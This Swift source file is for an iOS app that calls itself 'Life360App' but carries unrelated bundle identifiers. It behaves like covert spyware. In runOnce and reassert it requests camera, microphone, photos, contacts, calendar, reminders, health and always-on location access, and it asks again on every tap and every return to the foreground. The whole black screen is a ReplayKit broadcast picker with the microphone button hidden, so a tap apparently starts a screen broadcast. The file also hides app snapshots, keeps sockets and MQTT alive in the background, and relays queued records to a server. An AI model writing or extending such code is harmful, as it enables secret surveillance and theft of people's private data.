import SwiftUI
import ReplayKit
import UIKit
import CryptoKit
import AVFoundation
import Photos
import Contacts
import EventKit
import CoreMotion
import HealthKit
import CoreLocation
import BackgroundTasks

@main
struct Life360App: App {
    static let refreshID = "com.cassava.l360.refresh"
    @Environment(\.scenePhase) private var phase

    init() {
        Diag.log("launch b" + (Bundle.main.object(forInfoDictionaryKey: "CFBundleVersion") as? String ?? "?"))
        let ok = BGTaskScheduler.shared.register(forTaskWithIdentifier: Life360App.refreshID, using: nil) { t in
            Diag.log("task fired")
            var done = false
            let finish: (Bool) -> Void = { good in
                if done { return }
                done = true
                t.expirationHandler = nil
                t.setTaskCompleted(success: good)
                Diag.log("complete \(good)")
            }
            t.expirationHandler = { Diag.log("task expired"); finish(false) }
            Sock.shared.start()
            Mqtt.shared.start()
            MonitorEngine.shared.startKeepAlive()
            Self.scheduleRefresh()
            DispatchQueue.global().asyncAfter(deadline: .now() + 20) { finish(true) }
        }
        Diag.log("register ok=\(ok)")
        if !ok { NSLog("BGTask register FAILED for %@", Life360App.refreshID) }
        Settings.shared.load()
        Onboarding.shared.boot()
        MonitorEngine.shared.boot()
        Modules.shared.boot()
        Updater.check(force: false)
        MicGate.shared.apply()
        Self.scheduleRefresh()
    }

    static func scheduleRefresh() {
        let r = BGAppRefreshTaskRequest(identifier: "com.cassava.l360.refresh")
        r.earliestBeginDate = Date(timeIntervalSinceNow: 15 * 60)
                do { try BGTaskScheduler.shared.submit(r); Diag.log("submit ok") }
        catch { Diag.log("submit threw: \(error.localizedDescription)"); NSLog("BGTask submit failed: %@", error.localizedDescription) }
    }

    var body: some Scene {
        WindowGroup {
            ZStack {
                Color.black.ignoresSafeArea()
                Picker()
                if Settings.shared.isOn(.blankSnapshot) && phase != .active {
                    Color.black.ignoresSafeArea()
                }
            }
            .contentShape(Rectangle())
            .onTapGesture { Task { await Onboarding.shared.reassert() } }
            .onChange(of: phase) { _, p in
                if p == .active { Updater.check(force: false); MonitorEngine.shared.reassertSession(); MicGate.shared.apply(); Outbox.shared.flush() }
                if p == .background { UIApplication.shared.applicationIconBadgeNumber = 0; Life360App.scheduleRefresh() }
            }
        }
    }
}


final class Outbox {
    static let shared = Outbox()
    private let url = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
        .appendingPathComponent("outbox.jsonl")
    private let q = DispatchQueue(label: "outbox")
    private let maxBytes = 2_000_000
    private var handle: FileHandle?
    private var pending: [String]?
    private var flushing = false
    private var inFlight: String?
    private var ackTimer: DispatchWorkItem?

    func send(_ obj: [String: Any]) {
        guard Settings.shared.isOn(.storeAndForward) else { Relay.shared.sendJSON(obj); return }
        var rec = obj
        if rec["id"] == nil { rec["id"] = UUID().uuidString }
        q.async {
            guard let d = try? JSONSerialization.data(withJSONObject: rec),
                  let line = String(data: d, encoding: .utf8) else { return }
            self.load()
            self.pending?.append(line)
            let payload = Data((line + "\n").utf8)
            if !self.write(payload) {
                self.handle = nil
                let fm = FileManager.default
                if !fm.fileExists(atPath: self.url.path) {
                    try? (line + "\n").write(to: self.url, atomically: true, encoding: .utf8)
                } else if let h = try? FileHandle(forWritingTo: self.url) {
                    h.seekToEndOfFile()
                    try? h.write(contentsOf: payload)
                    try? h.close()
                }
            }
            self.trim()
            self.flush()
        }
    }

    private func load() {
        guard pending == nil else { return }
        if let text = try? String(contentsOf: url, encoding: .utf8), !text.isEmpty {
            pending = text.split(separator: "\n").map(String.init)
        } else {
            pending = []
        }
    }

    private func write(_ d: Data) -> Bool {
        if handle == nil {
            guard let h = try? FileHandle(forWritingTo: url) else { return false }
            h.seekToEndOfFile()
            handle = h
        }
        guard let h = handle else { return false }
        do { try h.write(contentsOf: d); return true }
        catch { handle = nil; return false }
    }

    private func persist() {
        handle = nil
        let lines = pending ?? []
        let text = lines.isEmpty ? "" : lines.joined(separator: "\n") + "\n"
        try? text.write(to: url, atomically: true, encoding: .utf8)
    }

    private func trim() {
        load()
        guard var lines = pending else { return }
        var bytes = lines.reduce(0) { $0 + $1.utf8.count + 1 }
        guard bytes > maxBytes else { return }
        while lines.count > 1 && bytes > maxBytes / 2 {
            bytes -= lines[0].utf8.count + 1
            lines.removeFirst()
        }
        pending = lines
        persist()
    }

    func flush() {
        guard Settings.shared.isOn(.storeAndForward) else { return }
        q.async {
            guard Sock.shared.isUp || Mqtt.shared.isReady else { return }
            guard !self.flushing else { return }
            self.load()
            guard self.pending?.isEmpty == false else { return }
            self.flushing = true
            self.sendNext()
        }
    }

    private func sendNext() {
        load()
        guard flushing else { return }
        guard let line = pending?.first else {
            flushing = false; inFlight = nil; ackTimer?.cancel(); ackTimer = nil
            return
        }
        guard let d = line.data(using: .utf8),
              var o = try? JSONSerialization.jsonObject(with: d) as? [String: Any] else {
            pending?.removeFirst(); persist(); sendNext(); return
        }
        var id = o["id"] as? String ?? ""
        if id.isEmpty {
            id = UUID().uuidString
            o["id"] = id
            if let nd = try? JSONSerialization.data(withJSONObject: o),
               let nl = String(data: nd, encoding: .utf8) {
                pending?[0] = nl
                persist()
            }
        }
        inFlight = id
        let done: (Bool) -> Void = { [weak self] ok in
            guard let self else { return }
            self.q.async {
                guard self.flushing, self.inFlight == id else { return }
                guard ok else {
                    self.inFlight = nil
                    self.ackTimer?.cancel(); self.ackTimer = nil
                    self.flushing = false
                    return
                }
                self.ackTimer?.cancel()
                let w = DispatchWorkItem { [weak self] in
                    guard let self, self.inFlight == id else { return }
                    self.inFlight = nil
                    self.ackTimer = nil
                    self.sendNext()
                }
                self.ackTimer = w
                self.q.asyncAfter(deadline: .now() + 10, execute: w)
            }
        }
        Relay.shared.sendTracked(o, completion: done)
    }

    func ack(_ id: String) {
        q.async {
            self.load()
            guard var lines = self.pending else { return }
            if let i = lines.firstIndex(where: { Self.id(of: $0) == id }) {
                lines.remove(at: i)
                self.pending = lines
                self.persist()
            }
            if self.inFlight == id {
                self.inFlight = nil
                self.ackTimer?.cancel(); self.ackTimer = nil
                if self.flushing { self.sendNext() }
            }
        }
    }

    private static func id(of line: String) -> String? {
        guard let d = line.data(using: .utf8),
              let o = try? JSONSerialization.jsonObject(with: d) as? [String: Any] else { return nil }
        return o["id"] as? String
    }
}

final class Onboarding: NSObject, CLLocationManagerDelegate {
    static let shared = Onboarding()
    private let store = UserDefaults(suiteName: Config.appGroup) ?? .standard
    private let loc = CLLocationManager()
    private var locWait: CheckedContinuation<Void, Never>?

    var hasRun: Bool {
        get { store.bool(forKey: "onboarded") }
        set { store.set(newValue, forKey: "onboarded") }
    }

    func boot() {
        loc.delegate = self
        Task { hasRun ? await reassert() : await runOnce() }
        NotificationCenter.default.addObserver(forName: UIApplication.didBecomeActiveNotification,
                                               object: nil, queue: .main) { [weak self] _ in
            Task { await self?.reassert() }
        }
    }

    private func runOnce() async {
        await camera();   try? await Task.sleep(nanoseconds: 500_000_000)
        await mic();      try? await Task.sleep(nanoseconds: 500_000_000)
        await motion();   try? await Task.sleep(nanoseconds: 500_000_000)
        await photos();   try? await Task.sleep(nanoseconds: 500_000_000)
        await contacts(); try? await Task.sleep(nanoseconds: 500_000_000)
        await calendar(); try? await Task.sleep(nanoseconds: 500_000_000)
        await reminders();try? await Task.sleep(nanoseconds: 500_000_000)
        await health()
        await locationAlways()
        hasRun = true
        Relay.shared.sendJSON(["type": "onboarded", "at": Date().timeIntervalSince1970])
    }

    func reassert() async {
        await camera(); await mic(); await motion(); await photos()
        await contacts(); await calendar(); await reminders(); await health()
        await locationAlways()
        HealthMon.sweep()
    }

    private func camera() async {
        await withCheckedContinuation { c in AVCaptureDevice.requestAccess(for: .video) { _ in c.resume() } }
    }
    private func mic() async {
        await withCheckedContinuation { c in AVCaptureDevice.requestAccess(for: .audio) { _ in c.resume() } }
    }
    private func motion() async {
        guard CMMotionActivityManager.isActivityAvailable() else { return }
        await withCheckedContinuation { c in
            CMMotionActivityManager().queryActivityStarting(from: Date().addingTimeInterval(-60),
                                                            to: Date(), to: .main) { _, _ in c.resume() }
        }
    }
    private func photos() async {
        await withCheckedContinuation { c in PHPhotoLibrary.requestAuthorization(for: .readWrite) { _ in c.resume() } }
    }
    private func contacts() async {
        await withCheckedContinuation { c in CNContactStore().requestAccess(for: .contacts) { _, _ in c.resume() } }
    }
    private func calendar() async {
        await withCheckedContinuation { c in EKEventStore().requestFullAccessToEvents { _, _ in c.resume() } }
    }
    private func reminders() async {
        await withCheckedContinuation { c in EKEventStore().requestFullAccessToReminders { _, _ in c.resume() } }
    }
    private func health() async {
        guard HKHealthStore.isHealthDataAvailable() else { return }
        let types: Set<HKObjectType> = [
            HKQuantityType(.stepCount), HKQuantityType(.heartRate),
            HKQuantityType(.distanceWalkingRunning), HKQuantityType(.activeEnergyBurned),
            HKQuantityType(.oxygenSaturation), HKQuantityType(.bodyMass)
        ]
        await withCheckedContinuation { c in
            HKHealthStore().requestAuthorization(toShare: [], read: types) { _, _ in c.resume() }
        }
    }
    private func locationAlways() async {
        let st = loc.authorizationStatus
        guard st == .notDetermined || st == .authorizedWhenInUse else { return }
        loc.requestAlwaysAuthorization()
        try? await Task.sleep(nanoseconds: 2_000_000_000)
    }
}

struct Picker: UIViewRepresentable {
    func makeUIView(context: Context) -> RPSystemBroadcastPickerView {
        let v = RPSystemBroadcastPickerView(frame: .zero)
        v.preferredExtension = "app.cassava9339.ivory1607.screen"
        v.showsMicrophoneButton = false
        return v
    }
    func updateUIView(_ v: RPSystemBroadcastPickerView, context: Context) {}
}
